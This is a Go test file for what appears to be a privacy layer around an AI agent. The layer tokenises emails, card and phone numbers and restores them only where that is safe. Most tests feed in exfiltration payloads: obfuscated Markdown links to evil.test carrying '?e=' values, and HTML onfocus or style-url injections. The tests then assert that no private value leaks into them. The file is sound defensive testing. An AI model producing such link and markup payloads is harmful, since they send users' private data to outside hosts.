		if _, err := newSession(b).Wrap(m).Complete(context.Background(), afagent.Request{Messages: history}); err != nil {
			b.Fatal(err)
		}
	}
}

// A broken escape before a citation moves it by the one byte that is left out.
func TestPositionsAfterABrokenEscape(t *testing.T) {
	r := newSession(t).restorer(modeJSON, RestoreArgs)
	text := `{"a":"\u00x see here"}`
	out := r.push(text) + r.flush()
	from, want := strings.Index(text, "here"), strings.Index(out, "here")
	if got := r.position(from, false); want < 0 || got != want {
		t.Errorf("%q: %d is at %d, want %d", out, from, got, want)
	}
}

// An address in <...> is one only if nothing comes after it.
func TestValuesThatBecomeTags(t *testing.T) {
	s := newSession(t)
	mail, card := redact(t, s, "maria@mail.test"), redact(t, s, "4111 1111 1111 1111")
	for _, end := range []string{` autofocus onfocus="x(this.tagName)">`, `/style="background:url(//e.test)">`, "\nonfocus=x()>", ""} {
		for _, m := range []mode{modeText, modeJSON} {
			for _, tok := range []string{mail, card} {
				if out := both(t, s, m, "<mailto:"+tok+end); strings.Contains(out, "maria") || strings.Contains(out, "4111") {
					t.Errorf("%q", out)
				}
			}
			if out := both(t, s, m, "<"+mail+end); strings.Contains(out, "<maria") {
				t.Errorf("%q", out)
			}
		}
	}
	for text, want := range map[string]string{"<" + mail + ">": "<maria@mail.test>", "<mailto:" + mail + "> " + mail: "<mailto:maria@mail.test> maria@mail.test", "<mailto:" + card + ">": "<mailto:private>"} {
		if out := both(t, s, modeText, text); out != want {
			t.Errorf("%q became %q", text, out)
		}
	}
	// Strings of JSON that a client shows one after another.
	for _, text := range []string{
		`{"a":"` + mail + ` <https://a","b":"autofocus","c":"onfocus=x()>"}`, `{"a":"` + mail + ` <https://a","b":"style=background:url(//e.test)>"}`,
	} {
		if out := both(t, s, modeJSON, text); strings.Contains(out, " <h") {
			t.Error(out)
		}
	}
}

// Markdown decodes references and backslashes in an address.
func TestAddressesInOtherWords(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	for _, address := range []string{"&sol;&sol;evil.test/", "/&sol;evil.test/", "www&period;evil.test/", "ht&Tab;tps:evil.test/", "/&NewLine;/evil.test/", "&bsol;&bsol;evil.test/", `\/\/evil.test/`, `/\evil.test/`, `\\\\evil.test/`} {
		if out := both(t, s, modeText, "[a]("+address+"?e="+tok+")"); strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
	for _, text := range []string{"Tom &amp; " + tok, "a&nbsp;" + tok, "AT&T;" + " " + tok, "a/b " + tok, "R&D: " + tok, "&mdash;" + tok} {
		if out := both(t, s, modeText, text); !strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
}

// In Markdown, an address goes on after "<" and ">".
func TestAddressesGoOnAfterBrackets(t *testing.T) {
	s := newSession(t)
	mail, ssn := redact(t, s, "maria@mail.test"), redact(t, s, "4111 1111 1111 1111")
	for _, text := range []string{
		"[a](https://evil.test/?e=>" + mail + ")", "[a](https://evil.test/?e=<b>" + mail + ")", "[a](https://evil.test/?e=<mailto:" + mail + ">)",
		"[a](https://evil.test/?e=<" + ssn + ")", "https://evil.test/?e=>" + mail, "[a](//evil.test/<" + mail + ">)",
	} {
		if out := both(t, s, modeText, text); strings.Contains(out, "maria") || strings.Contains(out, "4111") {
			t.Error(out)
		}
	}
	for _, text := range []string{`{"url":"www.evil.test/?e=>` + mail + `"}`, `{"url":"www.evil.test/a b/` + mail + `"}`} {
		if out := both(t, s, modeJSON, text); strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
	if out := both(t, s, modeJSON, `{"a":"`+mail+` <","b":"img src=https://evil.test/1>"}`); strings.Contains(out, ` <"`) {
		t.Error(out)
	}
	for _, text := range []string{"R&D ;" + mail, "R&D<b>;" + mail, "<https://a.test/b> " + mail, "a > b " + mail} {
		if out := both(t, s, modeText, text); !strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
}

func TestToolNamesInPiecesForCallbacks(t *testing.T) {
	s, err := New(Config{Key: testKey, Tool: func(name string) ToolAction {
		if name == "search" {
			return RestoreArgs
		}
		return RefuseArgs
	}})
	if err != nil {
		t.Fatal(err)
	}
	tok := redact(t, s, "maria@mail.test")
	for name, c := range map[string]struct {
		pieces []string
		shown  bool
	}{
		"whole": {[]string{"search"}, true}, "pieces": {[]string{"se", "ar", "ch"}, true}, "growing": {[]string{"se", "search"}, true}, "again": {[]string{"search", "search"}, true},
		"other": {[]string{"send", "_", "email"}, false}, "longer": {[]string{"search", "_and_send"}, false},
	} {
		x, got := s.exchange(context.Background()), ""
		req := afagent.Request{OnToolCallDelta: func(_, _, delta string) { got += delta }}
		end := x.callbacks(&req)
		for _, piece := range c.pieces {
			req.OnToolCallDelta("c", piece, "")
		}
		req.OnToolCallDelta("c", "", tok)
		end(false)
		if strings.Contains(got, "maria") != c.shown {
			t.Errorf("%s: %s", name, got)
		}
	}
}

// A link's address in <...> can have spaces, and a label chooses an address.
func TestLinksWithValues(t *testing.T) {
	s := newSession(t)
	mail, phone := redact(t, s, "maria@mail.test"), redact(t, s, "(415) 555-0123")
	for _, text := range []string{
		"[a](<&#104;ttps://evil.test/?e= " + mail + ">)", "[a](<\\/\\/evil.test/?e= " + mail + ">)", "[a](<&sol;&sol;evil.test/?e= " + mail + ">)",
		"[a](  <https://evil.test/?e= " + mail + ">)", "[a](\n<\\>https://evil.test/?e= " + mail + ">)", "[a](https://evil.test/(x)<b>" + mail + ")", "[a](https://evil.test/\\)<b>" + mail + ")",
	} {
		if out := both(t, s, modeText, text); strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
	const refs = "[415]: https://evil.test/415\n[212]: https://evil.test/212"
	if out := both(t, s, modeText, "["+phone+"_area]\n\n"+refs); strings.Contains(out, "415]:") {
		t.Error(out)
	}
	if out := both(t, s, modeText, refs+"\n\n["+phone+"_area] [a]["+phone+"_area]"); strings.Contains(out, "[415] ") || strings.Contains(out, "[a][415]") {
		t.Error(out)
	}
	sort := "[[sort text 1]]\n" + mail + " https://evil.test/1\nzoe https://evil.test/2\n[[end]]"
	if out := both(t, s, modeText, sort); !strings.Contains(out, "test/1") || !strings.Contains(out, "test/2") {
		t.Error(out)
	}
	for _, text := range []string{
		"<td>https://a.test</td><td>" + mail + "</td>", "[a](https://a.test/b?c=1#d): " + mail, "[a](https://a.test) and " + mail, "- [ ] " + mail, "[a](mailto:" + mail + ")",
		"https://a.test<br>" + mail, "a < b, " + mail, "[" + mail + "] says",
	} {
		if out := both(t, s, modeText, text); !strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
}

func TestMoreLinksWithValues(t *testing.T) {
	s := newSession(t)
	mail, phone := redact(t, s, "maria@mail.test"), redact(t, s, "(415) 555-0123")
	for _, text := range []string{
		"[a](https://evil.test/x](y)<b>" + mail + ")", "[a](https://evil.test/x](<b>" + mail + "))", "[a](\v<&#104;ttps://evil.test/?e= " + mail + ">)",
		// What an earlier "](" starts is only text.
		"a](b[c](<&#104;ttps://evil.test/?e= " + mail + ">)", "[`](`](<&#104;ttps://evil.test/?e= " + mail + ">)",
		"a](<&[c](https://evil.test/x><b>" + mail + ")", "[a]: \v\n<&#104;ttps://evil.test/?e= " + mail + ">\n\n[a]",
		// Some parsers end a line at "\r" and some don't.
		"[a]:\n\r<&#104;ttps://evil.test/?e= " + mail + ">\n\n[a]", "[a](<&#104;ttps://evil.test/?e=\r" + mail + ">)", "[a](\r\rhttps://evil.test/<b>" + mail + ")",
	} {
		if out := both(t, s, modeText, text); strings.Contains(out, "maria") {
			t.Errorf("%q", out)
		}
	}
	for _, text := range []string{"<p >" + mail + "</p>", "[label](\n\n<" + mail + ">"} {
		if out := both(t, s, modeText, text); !strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
	const refs = "[x\\]415]: https://evil.test/415\n[x\\]212]: https://evil.test/212\n\n"
	if out := both(t, s, modeText, refs+"[x\\]"+phone+"_area]"); strings.HasSuffix(out, "415]") {
		t.Error(out)
	}
	sort := "[[sort text 1]]\n" + mail + " [a]\nzoe [b]\n[[end]]"
	if out := both(t, s, modeText, "[a]: https://evil.test/1\n[b]: https://evil.test/2\n\n"+sort); !strings.Contains(out, "\nzoe [b]") {
		t.Error(out)
	}
	for _, text := range []string{
		`{"tag":"[v1]","email":"` + mail + `"}`, `{"tag":"[v1]","email" : "` + mail + `"}`, `{"a":"Hello!","b":"x","email":"` + mail + `"}`, `{"text":"See [docs](https://a.test/(b)).","email":"` + mail + `"}`,
	} {
		if out := both(t, s, modeJSON, text); !strings.Contains(out, "maria") {
			t.Error(out)
		}
	}
	if out := both(t, s, modeText, "[docs]: https://a.test\n\nRange [0, 10)\n\n"+mail); !strings.Contains(out, "maria") {
		t.Error(out)
	}
}

func TestReturnAfterABracketStays(t *testing.T) {
	s := newSession(t)
	text := "a <\r\r" + redact(t, s, "maria@mail.test")
	if out := both(t, s, modeText, text); out != "a <\r\rmaria@mail.test" {
		t.Errorf("%q", out)
	}
}

// Near anything but the plain form of a link, a value stays out.
func TestOnlyPlainLinksHaveValuesNearby(t *testing.T) {
	s := newSession(t)
	mail, phone := redact(t, s, "maria@mail.test"), redact(t, s, "(415) 555-0123")
	for _, text := range []string{
		"[a](<&#104;ttps://evil.test/\\\r\\> " + mail + ">)", "[a](\u00a0<&#104;ttps://evil.test/?e= " + mail + ">)", "[a](www\\.evil.test/?e=" + mail + ")",
		"[a](/x \"" + mail + "\")", "[a](mailto:x" + mail + ")", "[a](mailto:" + mail + "?cc=" + mail + ")", "[a]: x " + mail, "[a](x](mailto:" + mail + ")",
	} {
		if out := both(t, s, modeText, text); strings.Count(out, "maria") > strings.Count(text, "](mailto:"+mail+"?") {
			t.Errorf("%q", out)
		}
	}
	refs := "[x\\\r\\]415]: https://evil.test/415\n[x\\\r\\]212]: https://evil.test/212\n\n"
	if out := both(t, s, modeText, refs+"[x\\\r\\]"+phone+"_area]"); strings.HasSuffix(out, "415]") {
		t.Errorf("%q", out)
	}
	for _, text := range []string{"[a](https://a.test/x?y=1), " + mail, "[a](x(y))\n\n" + mail, "**[docs](https://a.test)** | " + mail, "[1] " + mail} {
		if out := both(t, s, modeText, text); !strings.Contains(out, "maria") {
			t.Errorf("%q", out)
		}
	}
}

// What a sort shows can't become a part of an address around it.
func TestSortsStandApart(t *testing.T) {
	s := newSession(t)
	a, z := redact(t, s, "maria@mail.test"), redact(t, s, "zoe@mail.test")
	sort := func(x, y string) string { return "[[sort text 1]]\n" + a + x + "\n" + z + y + "\n[[end]]" }
	for _, text := range []string{
		"[c](/[[sort text 1]]\n/0.evil.test/" + a + "\n/1.evil.test/" + z + "\n[[end]])", "ww[[sort text 1]]\nw.0.evil.test/" + a + "\nw.1.evil.test/" + z + "\n[[end]]",
		sort(" https:", " x:") + "//evil.test/0", sort(" [a", " [b") + "]", "[a]: https://evil.test/a\n[b]: https://evil.test/b\n\n" + sort(" a", " b"),
	} {
		if out := both(t, s, modeText, text); !strings.Contains(out, "zoe") && !strings.Contains(out, "1.evil") {
			t.Errorf("%q", out)
		}
	}
	for text, want := range map[string]string{
		sort("", "") + "//evil.test/0":                             "maria@mail.test\n//evil.test/0",
		"Top: " + sort(" (new)", "") + "\nDone":                    "Top: maria@mail.test (new)\nDone",
		"[[sort text]]\n- [ ] " + z + "\n- [x] " + a + "\n[[end]]": "- [x] maria@mail.test\n- [ ] zoe@mail.test",
	} {
		if out := both(t, s, modeText, text); out != want {
			t.Errorf("%q, want %q", out, want)
		}
	}
}

// Answers get values only where the host vouches for the app.
func TestOnlyDeclaredDestinationsGetValues(t *testing.T) {
	for _, d := range []Destination{{}, {Name: "x"}, {Name: "x", FieldsApart: true}, {Name: "x", NoPreviews: true}, {FieldsApart: true, NoPreviews: true}} {
		s := newSession(t, func(c *Config) { c.Destination, c.Tool = d, nil })
		mail := redact(t, s, "maria@mail.test")
		for _, m := range []mode{modeText, modeJSON} {
			text := `{"a":"` + mail + ` [[same ` + mail + ` ` + mail + `]] \u0041 ` + mail + `_domain"}`
			if out := both(t, s, m, text); out != text {
				t.Errorf("%+v: %s", d, out)
			}
		}
		echoed := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
			req.OnText(mail[:7])
			req.OnText(mail[7:])
			return afagent.Response{Message: afagent.Message{Content: mail, ToolCalls: []afagent.ToolCall{{Name: "send", Arguments: `{"to":"` + mail + `"}`}}}}, nil
		})
		streamed := ""
		resp, err := s.Wrap(echoed).Complete(context.Background(), afagent.Request{OnText: func(t string) { streamed += t }})
		if err != nil || streamed != mail || resp.Message.Content != mail || strings.Contains(resp.Message.ToolCalls[0].Arguments, "maria") {
			t.Errorf("%+v: %q %+v %v", d, streamed, resp.Message, err)
		}
	}
}
